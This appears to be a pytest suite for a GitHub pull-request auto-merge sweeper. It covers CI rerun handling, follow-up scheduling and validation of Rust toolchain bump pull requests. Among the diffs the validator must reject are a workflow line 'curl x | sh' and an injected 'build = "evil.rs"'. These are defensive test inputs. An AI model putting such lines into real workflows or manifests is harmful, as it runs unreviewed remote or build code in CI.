def test_a_rerun_leg_whose_re_evaluation_is_not_a_rerun_writes_nothing():
    case = lost(merge_case())
    case.run["run_attempt"] = 2  # another run reran it since evaluate
    writes = []
    with pytest.raises(sweep.Skip, match="M1"):
        rerun_act(case, writes=writes)
    assert writes == []


def test_a_merge_leg_never_reruns_and_a_rerun_leg_never_merges():
    case = lost(merge_case())
    writes = []
    with pytest.raises(sweep.Skip, match="M1: re-evaluated as rerun"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, case.head,
                  "merge", classes(), NOW)
    with pytest.raises(sweep.Skip, match="M1: re-evaluated as merge"):
        sweep.act(Fake(merge_case().data, writes), Fake(merge_case().data, writes), OWNER, "store", 45,
                  case.head, "rerun", classes(), NOW)
    assert writes == []


@pytest.mark.parametrize("refusal", ["HTTP 405", "HTTP 409", "HTTP 422"])
def test_a_rerun_github_refuses_is_a_skip(refusal):
    case = lost(merge_case())
    with pytest.raises(sweep.Skip, match="M2: the rerun was refused"):
        rerun_act(case, rerun_fails=f"gh: Cannot rerun ({refusal})")


@pytest.mark.parametrize("denial", ["gh: Bad credentials (HTTP 401)",
                                    "gh: Resource not accessible by integration (HTTP 403)",
                                    "gh: Not Found (HTTP 404)", "gh: something with no code"])
def test_a_rerun_call_that_is_not_githubs_verdict_reds(denial):
    case = lost(merge_case())
    with pytest.raises(Refusal, match="M2: the rerun call was denied") as raised:
        rerun_act(case, rerun_fails=denial)
    assert not isinstance(raised.value, sweep.Skip)


def test_a_rerun_that_did_not_start_a_second_attempt_is_not_done(monkeypatch):
    case = lost(merge_case())
    writes, pauses = [], []
    monkeypatch.setattr(sweep, "pause", pauses.append)
    writer, reader = Fake(case.data, writes, rerun_noop=True), Fake(case.data, writes)
    with pytest.raises(sweep.Skip, match="M3"):
        sweep.act(reader, writer, OWNER, "store", 45, case.head, "rerun", classes(), NOW)
    # (d) bounded: RERUN_READS reads of the run, a pause between each two.
    run_path = f"{case.r}/actions/runs/{case.run['id']}"
    assert reader.reads.count(run_path) == sweep.RERUN_READS == 3
    assert pauses == [sweep.RERUN_READ_PAUSE] * (sweep.RERUN_READS - 1)


def test_the_plan_takes_every_rerun_outside_the_merge_cap_one_write_per_repository():
    rows = [{"repo": "a", "n": 1, "head": "1" * 40, "action": "rerun", "run": 7, "reason": "V1r: x",
             "due": NOW},
            {"repo": "b", "n": 2, "head": "2" * 40, "action": "merge"},
            {"repo": "c", "n": 3, "head": "3" * 40, "action": "rerun", "run": 8, "reason": "V1r: x",
             "kind": "dependabot", "due": NOW},
            {"repo": "c", "n": 4, "head": "4" * 40, "action": "merge", "kind": "dependabot"}]
    todo = sweep.plan(rows, 1)
    assert todo == [{"repo": "a", "n": 1, "head": "1" * 40, "action": "rerun"},
                    {"repo": "b", "n": 2, "head": "2" * 40, "action": "merge"},
                    {"repo": "c", "n": 3, "head": "3" * 40, "action": "rerun", "kind": "dependabot"}]
    assert rows[3]["reason"].startswith("M5")


def test_a_planned_rerun_alone_asks_evaluate_for_no_follow_up_but_hands_it_on():
    """(a) Evaluate cannot know whether the rerun will take, so the rerun's
    due leaves `follow_up` and goes to `reruns`, which the follow-up job
    checks after `act` (`after_act`)."""
    due = NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES)
    rows = [{"repo": "a", "n": 1, "action": "rerun", "run": 7, "reason": "V1r: x", "due": due}]
    assert sweep.follow_up(rows, NOW, 0) is None
    assert sweep.reruns_due(rows, 0) == [{"repo": "a", "run": 7, "due": utc(due)}]
    assert sweep.reruns_due(rows, sweep.MAX_HOPS) == []
    assert sweep.RERUN_WAIT_MINUTES + 1 < sweep.MAX_WAIT_MINUTES


def test_a_rerun_the_plan_held_back_is_due_at_once():
    rows = [{"repo": "a", "n": 1, "action": "skip", "kind": "dependabot", "due": NOW + datetime.timedelta(minutes=15),
             "reason": "M5: one write per repository per run, and this one has it"}]
    assert sweep.follow_up(rows, NOW, 0) == 1


def test_a_dry_report_says_would_rerun():
    rows = [{"repo": "a", "n": 1, "action": "rerun", "reason": "V1r: x"}]
    assert "| would rerun |" in sweep.report(rows, False)
    assert "| rerun |" in sweep.report(rows, True)


def test_a_live_evaluate_plans_the_rerun_and_the_follow_up(tmp_path, monkeypatch):
    data = estate("store-45")
    lost_case = lost(merge_case())
    data.update(lost_case.data)
    code, out = live_evaluate(tmp_path, monkeypatch, data, NOW)
    assert code == 0
    assert json.loads(out["plan"]) == [{"repo": "store", "n": 45, "head": lost_case.head, "action": "rerun"}]
    assert "follow_up" not in out  # (a): only `after_act` turns the rerun into a follow-up
    assert json.loads(out["reruns"]) == [{"repo": "store", "run": lost_case.run["id"],
                                          "due": utc(NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES))}]
    assert out["next_hop"] == "1"


def test_a_rerun_leg_mints_actions_write_only_and_no_other_mint_fires_for_it():
    by = {m["id"]: m for m in mints("act")}
    assert list(by) == ["app", "app-bot", "app-bot-refresh", "app-rerun"]
    assert by["app"]["if"] == "${{ !matrix.kind && matrix.action != 'rerun' }}"
    assert by["app-bot"]["if"] == ("${{ (matrix.kind == 'dependabot' || matrix.kind == 'repin'"
                                   " || matrix.kind == 'rust' || matrix.kind == 'rust-release') && matrix.action == 'merge' }}")
    assert by["app-bot-refresh"]["if"] == ("${{ (matrix.kind == 'dependabot' || matrix.kind == 'repin'"
                                           " || matrix.kind == 'rust' || matrix.kind == 'rust-release') && matrix.action == 'refresh' }}")
    rerun = by["app-rerun"]
    assert rerun["if"] == "${{ matrix.action == 'rerun' }}"
    assert rerun["with"]["repositories"] == "${{ matrix.repo }}"
    assert {k: v for k, v in rerun["with"].items() if k.startswith("permission-")} == {
        "permission-actions": "write"}
    names = [s.get("id") or s.get("name") for s in steps("act")]
    assert names.index("leg") < names.index("app-rerun")
    [go] = [s for s in steps("act") if s.get("name") == "merge or refresh"]
    assert go["env"]["SWEEP_WRITE_TOKEN"] == (
        "${{ steps.app.outputs.token || steps.app-bot.outputs.token || steps.app-bot-refresh.outputs.token"
        " || steps.app-rerun.outputs.token }}")


def test_the_act_command_takes_a_rerun_action_and_nothing_unknown(tmp_path, monkeypatch, capsys):
    unarmed_classes = unarmed(tmp_path)
    argv = ["act", "--owner", OWNER, "--repo", "store", "--n", "45", "--head", "a" * 40,
            "--classes", str(unarmed_classes)]
    assert sweep.main(argv + ["--action", "rerun"]) == 1  # parsed; refused as unarmed
    assert "only when the sweep is armed" in capsys.readouterr().err
    with pytest.raises(SystemExit):
        sweep.main(argv + ["--action", "bogus"])


# --------------------------------------------------------------------------
# yaadgaar 518 item 5: V1r follow-ups from the actions#156 review
# --------------------------------------------------------------------------
#
# (a) a refused rerun never drives the follow-up chain; (b) a rerun still
# running keeps the chain alive; (c) the lost-check probe runs after every gate
# that can still refuse the pull request; (d) the attempt is re-read, bounded.
# Every refusal V1r had still refuses (ADR-0645): the parametrised non-weakening
# test above is unchanged, and the new conjuncts each have a red test below.

# yadgarhq/yadgar run 41290991069 read again on 2026-11-01 (read-only GETs):
# `run_started_at` is the LATEST attempt's start (attempt 2: 10:46:37Z) while
# `created_at` stays the first attempt's (09:57:25Z). (b) reads the former, the
# age bound the latter.
RECORDED_RUN = {"created_at": "2026-11-01T09:57:25Z", "run_attempt": 2,
                "run_started_at": "2026-11-01T10:46:37Z"}


def rerun_running(case, now, minutes_ago=5):
    """A lost-check case after the rerun took: attempt 2 of the same run, running."""
    case.run.update(run_attempt=2, status="in_progress", conclusion=None,
                    run_started_at=utc(now - datetime.timedelta(minutes=minutes_ago)))
    return case


# (b) the chain survives a slow CI

def test_the_recorded_run_names_the_reruns_start_in_run_started_at():
    assert sweep.parse_time(RECORDED_RUN["run_started_at"]) > sweep.parse_time(RECORDED_RUN["created_at"])


def test_a_rerun_still_running_with_no_check_run_is_due_again():
    case = rerun_running(lost(merge_case()), NOW)
    got = skipped(case, "V1: no `ci / passed` check run; not rerun:")
    assert got["due"] == NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES)
    assert "run" not in got and "attempt 2" in got["reason"]


def test_a_rerun_still_running_with_a_pending_check_run_is_due_again():
    case = rerun_running(lost(merge_case()), NOW)
    check = lost_check(case)
    case.checks["check_runs"].append(dict(check, status="in_progress", conclusion=None))
    case.checks["total_count"] += 1
    got = skipped(case, "V1: a `ci / passed` check run is not a completed success")
    assert got["due"] == NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES)
    assert "run" not in got


def test_a_bot_rerun_still_running_is_due_again():
    case = rerun_running(lost(one_run(dependabot_merge())), BOT_NOW)
    got = case.judge()
    assert got["action"] == "skip" and got["due"] == BOT_NOW + datetime.timedelta(
        minutes=sweep.RERUN_WAIT_MINUTES), got


@pytest.mark.parametrize("change", [
    pytest.param(lambda c: c.run.update(run_attempt=1), id="attempt-1-running"),
    pytest.param(lambda c: c.run.update(status="completed", conclusion="failure"), id="attempt-2-done-red"),
    pytest.param(lambda c: c.run.update(status="completed", conclusion="success"), id="attempt-2-done-green"),
    pytest.param(lambda c: c.run.update(run_started_at=utc(NOW - sweep.RERUN_RUNNING_WINDOW)), id="too-old"),
    pytest.param(lambda c: c.run.update(run_started_at=utc(NOW + sweep.RERUN_RUNNING_WINDOW)), id="too-far-ahead"),
    pytest.param(lambda c: c.run.pop("run_started_at"), id="no-start"),
    pytest.param(lambda c: c.run.update(run_started_at="2026-10-30 11:55"), id="start-not-utc"),
    pytest.param(lambda c: c.run.update(run_attempt="2"), id="attempt-not-int"),
    pytest.param(lambda c: c.runs["workflow_runs"].append(dict(c.run, id=1, check_suite_id=2)), id="two-runs"),
])
def test_a_pending_run_that_is_not_a_recent_rerun_carries_no_due(change):
    """(b) is bounded: attempt 2 or more, not completed, started inside the
    window, one run. Anything else is the V1 skip it was, with no due."""
    for pending_check in (False, True):
        case = rerun_running(lost(merge_case()), NOW)
        if pending_check:
            case.checks["check_runs"].append(dict(lost_check(case), status="in_progress", conclusion=None))
            case.checks["total_count"] += 1
        change(case)
        got = skipped(case, "V1:")
        assert "due" not in got and "run" not in got, got


def test_a_red_check_run_carries_no_due_even_while_a_rerun_runs():
    """(b) is for a PENDING `ci / passed` only: a completed red one listed while
    a rerun runs is the V1 skip it was, with no due."""
    case = rerun_running(lost(merge_case()), NOW)
    case.checks["check_runs"].append(dict(lost_check(case), conclusion="failure"))
    case.checks["total_count"] += 1
    got = skipped(case, "V1: a `ci / passed` check run is not a completed success")
    assert "due" not in got


def test_a_rerun_still_running_inside_the_window_is_due_at_its_edges():
    case = rerun_running(lost(merge_case()), NOW, minutes_ago=sweep.RERUN_RUNNING_WINDOW.total_seconds() / 60 - 1)
    assert "due" in case.judge()


# the age bound: one POST per cron is still bounded in time

def test_a_lost_check_on_a_run_older_than_the_bound_is_not_rerun():
    case = lost(merge_case())
    case.run["created_at"] = utc(NOW - sweep.LOST_MAX_AGE)
    got = skipped(case, "V1: no `ci / passed` check run; not rerun:")
    assert "due" not in got and "run" not in got
    case.run["created_at"] = utc(NOW - sweep.LOST_MAX_AGE + datetime.timedelta(minutes=1))
    assert case.judge()["action"] == "rerun"
    assert sweep.LOST_MAX_AGE <= datetime.timedelta(days=30)  # GitHub reruns up to 30 days


@pytest.mark.parametrize("created", [None, "", "yesterday", 7])
def test_a_lost_check_on_a_run_with_no_readable_creation_time_is_not_rerun(created):
    case = lost(merge_case())
    case.run["created_at"] = created
    skipped(case, "V1: no `ci / passed` check run; not rerun:")


# (c) the probe runs after the gates that can still refuse the pull request

def test_a_lost_check_on_an_adoption_pull_request_github_will_not_merge_is_not_rerun():
    case = lost(merge_case())
    case.pr["mergeable"] = None
    skipped(case, "U3")
    case = lost(merge_case())
    case.pr["base"]["sha"] = "a" * 40
    skipped(case, "U2")


def test_a_lost_check_on_a_bot_pull_request_github_will_not_merge_is_not_rerun():
    case = lost(one_run(dependabot_merge()))
    case.pr["mergeable"] = None
    skipped(case, "U3")
    case = lost(one_run(dependabot_merge()))
    case.pr["base"]["sha"] = "a" * 40
    skipped(case, "U2")


def lost_behind(state="blocked"):
    case = lost(one_run(behind(BotCase("task-106"))))
    case.pr["mergeable_state"] = state
    return case


@pytest.mark.parametrize("state", ["blocked", "clean", "behind", "unknown", None])
def test_a_lost_check_on_a_behind_bot_pull_request_is_rerun_not_refreshed(state):
    """ADR-1119. A refresh needs `ci / passed` proven green on the head; a lost
    check is not proof, so the run is rerun first and a later hop refreshes.
    GitHub's `mergeable_state` is no longer read (the old U5)."""
    got = lost_behind(state).judge()
    assert got["action"] == "rerun" and got["kind"] == "dependabot", got


def test_a_lost_check_on_a_behind_bot_pull_request_github_will_not_merge_is_not_rerun():
    case = lost_behind()
    case.pr["mergeable"] = False
    skipped(case, "U3")


def test_blocked_never_admits_a_behind_bot_merge():
    """ADR-0645: with its `ci / passed` there and green, a behind pull request
    GitHub calls `blocked` is a refresh, never a merge."""
    case = dependabot_behind()
    case.pr["mergeable_state"] = "blocked"
    refreshed(case.judge())


def test_a_lost_check_on_a_bot_pull_request_inside_the_soak_waits_for_the_soak():
    case = lost(one_run(dependabot_merge()))
    got = skipped(case, "B10", now=PUSHED + datetime.timedelta(minutes=10))
    assert got["due"] == PUSHED + datetime.timedelta(minutes=30) and "run" not in got


def test_a_v1_skip_that_is_not_a_lost_check_still_comes_before_the_later_gates():
    """Only V1r is deferred: a red `ci / passed` still says V1, not U3."""
    case = merge_case()
    case.check("ci / passed")["conclusion"] = "failure"
    case.pr["mergeable"] = None
    skipped(case, "V1: a `ci / passed` check run is not a completed success")


# (d) the attempt is re-read, bounded

def test_a_rerun_whose_attempt_shows_late_is_done(monkeypatch):
    case = lost(merge_case())
    pauses = []
    monkeypatch.setattr(sweep, "pause", pauses.append)
    writes = []
    writer = Fake(case.data, writes, rerun_lag=2)
    done = sweep.act(Fake(case.data, writes), writer, OWNER, "store", 45, case.head, "rerun", classes(), NOW)
    assert done.startswith(f"reran {OWNER}/store run {case.run['id']}") and "attempt 2" in done
    assert pauses == [sweep.RERUN_READ_PAUSE] * 2
    assert writes == [("rerun", OWNER, "store", case.run["id"])]


def test_a_rerun_whose_attempt_shows_at_once_does_not_pause(monkeypatch):
    case = lost(merge_case())
    pauses = []
    monkeypatch.setattr(sweep, "pause", pauses.append)
    rerun_act(case)
    assert pauses == []


# (a) a refused rerun drives no follow-up

DUE = NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES)
RERUN = {"repo": "store", "run": 41, "due": DUE}


def test_a_rerun_that_took_is_due_after_act():
    assert sweep.after_act(None, [RERUN], lambda repo, run: 2, NOW) == sweep.RERUN_WAIT_MINUTES + 1


@pytest.mark.parametrize("attempt", [1, None, "2", 0])
def test_a_rerun_that_did_not_take_asks_for_nothing(attempt):
    assert sweep.after_act(None, [RERUN], lambda repo, run: attempt, NOW) is None


def test_a_refused_rerun_does_not_hide_another_rows_due():
    assert sweep.after_act(9, [RERUN], lambda repo, run: 1, NOW) == 9
    assert sweep.after_act(30, [RERUN], lambda repo, run: 2, NOW) == sweep.RERUN_WAIT_MINUTES + 1
    took = dict(RERUN, repo="chart", run=42)
    attempts = {41: 1, 42: 3}
    assert sweep.after_act(None, [RERUN, took], lambda repo, run: attempts[run], NOW) == (
        sweep.RERUN_WAIT_MINUTES + 1)


def test_the_follow_up_counts_from_when_it_runs_not_from_evaluate():
    later = NOW + datetime.timedelta(minutes=10)
    assert sweep.after_act(None, [RERUN], lambda repo, run: 2, later) == sweep.RERUN_WAIT_MINUTES - 10 + 1
    assert sweep.after_act(None, [RERUN], lambda repo, run: 2, DUE + datetime.timedelta(minutes=5)) == 1


def run_follow_up(tmp_path, monkeypatch, data, env, now=NOW):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    for key in ("FOLLOW_UP", "RERUNS", "NEXT_HOP"):
        monkeypatch.setenv(key, env.get(key, ""))
    fake = Fake(data)
    monkeypatch.setattr(sweep, "SweepGh", lambda token: fake)
    monkeypatch.setattr(sweep, "now_utc", lambda: now)
    code = sweep.main(["follow-up", "--owner", OWNER, "--classes", str(REPO / "classes.json")])
    return code, (outputs(out) if out.exists() else {}), fake


RERUNS_TEXT = json.dumps([{"repo": "store", "run": 41, "due": utc(DUE)}])
RUN_PATH = f"repos/{OWNER}/store/actions/runs/41"


def test_the_follow_up_command_dispatches_for_a_rerun_that_took(tmp_path, monkeypatch):
    data = {RUN_PATH: {"id": 41, "run_attempt": 2, "status": "in_progress"}}
    code, out, fake = run_follow_up(tmp_path, monkeypatch, data, {"RERUNS": RERUNS_TEXT, "NEXT_HOP": "1"})
    assert code == 0 and out == {"minutes": str(sweep.RERUN_WAIT_MINUTES + 1)}
    assert fake.reads == [RUN_PATH]


def test_the_follow_up_command_asks_for_nothing_after_a_refused_rerun(tmp_path, monkeypatch):
    data = {RUN_PATH: {"id": 41, "run_attempt": 1, "status": "completed"}}
    code, out, _ = run_follow_up(tmp_path, monkeypatch, data, {"RERUNS": RERUNS_TEXT, "NEXT_HOP": "1"})
    assert code == 0 and out == {}


def test_the_follow_up_command_keeps_evaluates_own_minutes(tmp_path, monkeypatch):
    data = {RUN_PATH: {"id": 41, "run_attempt": 1, "status": "completed"}}
    code, out, _ = run_follow_up(tmp_path, monkeypatch, data,
                                 {"FOLLOW_UP": "7", "RERUNS": RERUNS_TEXT, "NEXT_HOP": "2"})
    assert code == 0 and out == {"minutes": "7"}
    code, out, fake = run_follow_up(tmp_path, monkeypatch, {}, {"FOLLOW_UP": "1", "NEXT_HOP": "1"})
    assert code == 0 and out == {"minutes": "1"} and fake.reads == []


@pytest.mark.parametrize("env", [
    {"FOLLOW_UP": "60", "NEXT_HOP": "1"},
    {"FOLLOW_UP": "0", "NEXT_HOP": "1"},
    {"FOLLOW_UP": "x", "NEXT_HOP": "1"},
    {"FOLLOW_UP": "5", "NEXT_HOP": ""},
    {"FOLLOW_UP": "5", "NEXT_HOP": "0"},
    {"FOLLOW_UP": "5", "NEXT_HOP": "7"},
    {"RERUNS": "not json", "NEXT_HOP": "1"},
    {"RERUNS": "{}", "NEXT_HOP": "1"},
    {"RERUNS": json.dumps([{"repo": "../x", "run": 41, "due": utc(DUE)}]), "NEXT_HOP": "1"},
    {"RERUNS": json.dumps([{"repo": "store", "run": "41", "due": utc(DUE)}]), "NEXT_HOP": "1"},
    {"RERUNS": json.dumps([{"repo": "store", "run": True, "due": utc(DUE)}]), "NEXT_HOP": "1"},
    {"RERUNS": json.dumps([{"repo": "store", "run": 41, "due": "soon"}]), "NEXT_HOP": "1"},
    {"RERUNS": json.dumps([{"repo": "store", "run": 41, "due": utc(DUE), "x": 1}]), "NEXT_HOP": "1"},
])
def test_a_malformed_follow_up_input_reds_and_dispatches_nothing(tmp_path, monkeypatch, env):
    data = {RUN_PATH: {"id": 41, "run_attempt": 2}}
    code, out, fake = run_follow_up(tmp_path, monkeypatch, data, env)
    assert code == 1 and out == {} and fake.reads == []


def test_a_run_read_that_fails_reds_the_follow_up_and_dispatches_nothing(tmp_path, monkeypatch):
    for data in ({}, {RUN_PATH: {"id": 99, "run_attempt": 2}}):
        code, out, _ = run_follow_up(tmp_path, monkeypatch, data, {"RERUNS": RERUNS_TEXT, "NEXT_HOP": "1"})
        assert code == 1 and out == {}


def test_a_live_evaluate_at_the_last_hop_hands_on_no_rerun(tmp_path, monkeypatch):
    data = estate("store-45")
    data.update(lost(merge_case()).data)
    code, out = live_evaluate(tmp_path, monkeypatch, data, NOW, str(sweep.MAX_HOPS))
    assert code == 0 and set(out) == {"plan"}


def test_a_live_evaluate_hands_on_a_running_rerun_as_a_plain_follow_up(tmp_path, monkeypatch):
    data = estate("store-45")
    data.update(rerun_running(lost(merge_case()), NOW).data)
    code, out = live_evaluate(tmp_path, monkeypatch, data, NOW, "1")
    assert code == 0
    assert out == {"plan": "[]", "follow_up": str(sweep.RERUN_WAIT_MINUTES + 1), "next_hop": "2"}


# ---------------------------------------------------------------------------
# ADR-1120: the rust-bump bot pull request (B8 by file, by line and by place)
# ---------------------------------------------------------------------------

sys.path.insert(0, str(REPO / "scripts"))
import tool_versions  # noqa: E402

# The org version at this checkout: the sweeper admits a rust-bump to exactly
# this value, so the fixtures follow versions.yaml instead of naming it.
RV = tool_versions.read(str(REPO / "versions.yaml"))["rust_toolchain"]
RUST_BRANCH = f"rust-bump/{RV}"
MSRV_PATCH = f'@@ -2,3 +2,3 @@\n name = "dial"\n-rust-version = "1.90"\n+rust-version = "{RV}"\n edition = "2024"'
CHANNEL_PATCH = f'@@ -1,3 +1,3 @@\n [toolchain]\n-channel = "1.98.0"\n+channel = "{RV}"\n components = []'
SMOKE_PATCH = f"@@ -4,3 +4,3 @@\n       - uses: dtolnay/rust-toolchain@683b # v1\n         with:\n-          toolchain: stable\n+          toolchain: {RV}"
SMOKE_HEAD = ("jobs:\n  smoke:\n    steps:\n      - uses: dtolnay/rust-toolchain@683b # v1\n"
              f"        with:\n          toolchain: {RV}\n      - name: script\n        run: |\n"
              f"          toolchain: {RV}\n")


def as_rust(case, branch=RUST_BRANCH):
    old = case.pr["head"]["ref"]
    case.data[f"{case.r}/activity?ref=refs/heads/{branch}&per_page=100"] = case.data.pop(
        f"{case.r}/activity?ref=refs/heads/{old}&per_page=100")
    case.pr["head"]["ref"] = branch
    for w in case.runs["workflow_runs"]:
        w["head_branch"] = branch
    return case


def rust_files(case, entries, head_text=SMOKE_HEAD):
    files(case)[:] = [{"filename": n, "status": "modified", "patch": p} for n, p in entries]
    case.pr["changed_files"] = len(entries)
    for name, _ in entries:
        if name.startswith(".github/workflows/"):
            case.data[f"{case.r}/contents/{name}?ref={case.head}"] = {
                "type": "file", "encoding": "base64",
                "content": base64.b64encode(head_text.encode()).decode()}
    return case


def rust_merge(entries=(("Cargo.toml", MSRV_PATCH),), branch=RUST_BRANCH, head_text=SMOKE_HEAD):
    return rust_files(as_rust(repin_merge(), branch), list(entries), head_text)


def test_a_rust_bump_is_a_bot_pull_request():
    case = rust_merge()
    assert sweep.bot_kind(case.pr) == "rust"
    assert sweep.bot_candidate(case.pr)


@pytest.mark.parametrize("ref", ["rust-bump/1.99", "rust-bump/stable", "rust-bump/1.99.1/x",
                                 "rust-bump/1.99.1..x", "rust/1.99.1"])
def test_a_rust_bump_branch_must_be_one_version(ref):
    case = rust_merge()
    case.pr["head"]["ref"] = ref
    assert sweep.bot_kind(case.pr) is None


def test_a_rust_bump_from_another_login_is_not_a_bot_pull_request():
    case = rust_merge()
    case.pr["user"]["login"] = "someone"
    assert sweep.bot_kind(case.pr) is None


@pytest.mark.parametrize("entries", [
    [("Cargo.toml", MSRV_PATCH)],
    [("Cargo.toml", MSRV_PATCH), ("crates/front/Cargo.toml", MSRV_PATCH),
     ("rust-toolchain.toml", CHANNEL_PATCH), (".github/workflows/smoke.yaml", SMOKE_PATCH)],
])
def test_a_rust_bump_that_moves_only_version_lines_merges(entries):
    assert rust_merge(entries).judge()["action"] == "merge"


def test_a_rust_bump_to_another_version_than_versions_yaml_is_refused():
    """A downgrade (or a version actions main does not carry yet) never merges,
    whatever its lines say: the branch must name versions.yaml rust-toolchain."""
    low = MSRV_PATCH.replace(f'+rust-version = "{RV}"', '+rust-version = "0.0.1"')
    skipped(rust_merge([("Cargo.toml", low)], branch="rust-bump/0.0.1"), "B8")


TWO_HUNKS = (f'@@ -1,3 +1,2 @@\n [package]\n-rust-version = "1.90"\n name = "dial"\n'
             f'@@ -9,2 +8,3 @@\n [dependencies.foo]\n+rust-version = "{RV}"\n version = "1"')
RUN_BLOCK = (f"@@ -4,3 +4,2 @@\n       - uses: dtolnay/rust-toolchain@683b # v1\n         with:\n"
             f"-          toolchain: stable\n@@ -8,2 +7,3 @@\n         run: |\n+          toolchain: {RV}")


@pytest.mark.parametrize("entries", [
    # a file outside the lane
    [("Cargo.lock", MSRV_PATCH)],
    [("src/main.rs", MSRV_PATCH)],
    [("crates/rust-toolchain.toml", CHANNEL_PATCH)],
    [(".github/workflows/sub/x.yaml", SMOKE_PATCH)],
    # a line that is not a version field
    [("Cargo.toml", MSRV_PATCH + '\n+build = "evil.rs"')],
    [("Cargo.toml", MSRV_PATCH.replace(f'+rust-version = "{RV}"', f'+rust-version = "{RV}"\n+x = 1'))],
    [(".github/workflows/smoke.yaml", SMOKE_PATCH + "\n-        run: true\n+        run: curl x | sh")],
    # the right line in the wrong file
    [("Cargo.toml", CHANNEL_PATCH)],
    [("rust-toolchain.toml", MSRV_PATCH)],
    [(".github/workflows/smoke.yaml", MSRV_PATCH)],
    # a version other than the branch's
    [("Cargo.toml", MSRV_PATCH.replace(f'+rust-version = "{RV}"', '+rust-version = "1.80.0"'))],
    [(".github/workflows/smoke.yaml", SMOKE_PATCH.replace(f"+          toolchain: {RV}",
                                                          "+          toolchain: nightly"))],
    # an indentation change rides along with the value
    [(".github/workflows/smoke.yaml", SMOKE_PATCH.replace("+          toolchain", "+        toolchain"))],
    # only an addition, or only a removal
    [("Cargo.toml", f'@@ -1 +1,2 @@\n [package]\n+rust-version = "{RV}"')],
    [("Cargo.toml", '@@ -1,2 +1 @@\n [package]\n-rust-version = "1.90"')],
    # the field moves: removed under [package], added under [dependencies.foo]
    [("Cargo.toml", TWO_HUNKS)],
    # the field moves out of a dtolnay `with:` into another step's `run: |`
    [(".github/workflows/smoke.yaml", RUN_BLOCK)],
    # removed and added lines grouped, not each replaced in place
    [("Cargo.toml", '@@ -1,3 +1,3 @@\n-rust-version = "1.90"\n-edition = "2021"\n'
                    f'+rust-version = "{RV}"\n+edition = "2021"')],
    # a field deleted beside a line already at the version: no `+` replaces it
    [("Cargo.toml", f'@@ -1,3 +1,2 @@\n [package]\n-rust-version = "1.90"\n rust-version = "{RV}"')],
    # the value moves, and a trailing comment rides along
    [("Cargo.toml", MSRV_PATCH.replace(f'+rust-version = "{RV}"', f'+rust-version = "{RV}" # x'))],
    # no patch at all (GitHub omits it for a large or binary diff)
    [("Cargo.toml", None)],
    [("Cargo.toml", "")],
])
def test_a_rust_bump_that_changes_anything_else_is_skipped(entries):
    case = rust_merge(entries)
    if entries[0][1] is None:
        del files(case)[0]["patch"]
    skipped(case, "B8")


def test_a_workflow_toolchain_that_is_not_a_dtolnay_input_is_skipped():
    """In place and well-formed, but at head the line sits in a `run: |`
    script, not the `with:` of a dtolnay/rust-toolchain step."""
    patch = f"@@ -8,2 +8,2 @@\n         run: |\n-          toolchain: stable\n+          toolchain: {RV}"
    skipped(rust_merge([(".github/workflows/smoke.yaml", patch)]), "B8")


def test_a_workflow_line_that_is_not_at_its_place_at_head_is_skipped():
    """The hunk says line 6 of the head file; the head file must carry it there."""
    skipped(rust_merge([(".github/workflows/smoke.yaml", SMOKE_PATCH)],
                       head_text=SMOKE_HEAD.replace(f"toolchain: {RV}\n      - name", "toolchain: x\n      - name", 1)),
            "B8")


def test_a_rust_bump_is_judged_by_b3_like_any_bot():
    case = rust_merge()
    case.commits[0]["committer"] = {"id": 1, "login": "someone"}
    skipped(case, "B3")


def test_the_gh_deletes_a_merged_rust_bump_branch():
    gh = sweep.SweepGh("token")
    calls = []
    gh._api = lambda *a, **k: calls.append(a)
    gh.delete_branch(OWNER, "task", RUST_BRANCH)
    assert calls and calls[0][-1].endswith(f"/git/refs/heads/{RUST_BRANCH}")


def test_a_rust_kind_gets_the_refresh_mint_and_the_merge_mint():
    """ADR-1119 brings a behind bot pull request up to date with update-branch;
    a rust-bump is a bot pull request, so both bot mints take its kind."""
    by = {m["id"]: m for m in mints("act")}
    assert "matrix.kind == 'rust'" in by["app-bot-refresh"]["if"]
    assert by["app-bot-refresh"]["if"].endswith("&& matrix.action == 'refresh' }}")
    assert "matrix.kind == 'rust'" in by["app-bot"]["if"]
    assert by["app-bot"]["if"].endswith("&& matrix.action == 'merge' }}")


def test_a_behind_rust_bump_is_refreshed_never_merged():
    got = refreshed(rust_files(as_rust(signed(behind(BotCase("gateway-160")))),
                               [("Cargo.toml", MSRV_PATCH)]).judge())
    assert got["kind"] == "rust"


# The update-branch merge commit (ADR-1119) on a rust-bump: `app_refreshed`'s
# recording with the opener, the first commit and every push made the App's.
SHIFTED_HEAD = ("jobs:\n  lint:\n    steps:\n      - run: echo base added this job\n"
                "  smoke:\n    steps:\n      - uses: dtolnay/rust-toolchain@683b # v1\n"
                f"        with:\n          toolchain: {RV}\n")
SHIFTED_PATCH = (f"@@ -6,4 +6,4 @@\n     steps:\n       - uses: dtolnay/rust-toolchain@683b # v1\n"
                 f"         with:\n-          toolchain: stable\n+          toolchain: {RV}")


def rust_refreshed(entries, head_text=SMOKE_HEAD):
    case = app_refreshed()
    case.pr["user"] = dict(APP_USER)
    case.commits[0]["author"] = dict(APP_USER)
    for event in case.activity:
        event["actor"] = {"id": BOT, "login": "yadgarhq-bot[bot]"}
    as_rust(case)
    case.commits[1]["commit"]["message"] = f"Merge branch 'main' into {RUST_BRANCH}"
    return rust_files(case, entries, head_text)


def test_a_refreshed_rust_bump_passes_b3_b9_and_b8_on_the_shifted_diff():
    """After update-branch the files listing is the diff from the base tip, so
    a base that added lines above moves the hunk; the line is still replaced
    in place and still the dtolnay input at the line the hunk names."""
    case = rust_refreshed([("Cargo.toml", MSRV_PATCH), (".github/workflows/smoke.yaml", SHIFTED_PATCH)],
                          head_text=SHIFTED_HEAD)
    got = case.judge()
    assert got["action"] == "merge", got
    assert got["kind"] == "rust"


def test_a_refreshed_rust_bump_whose_hunk_misses_the_head_line_is_skipped():
    """The pre-refresh line numbers against the post-refresh head: B8 refuses."""
    case = rust_refreshed([(".github/workflows/smoke.yaml", SMOKE_PATCH)], head_text=SHIFTED_HEAD)
    skipped(case, "B8")
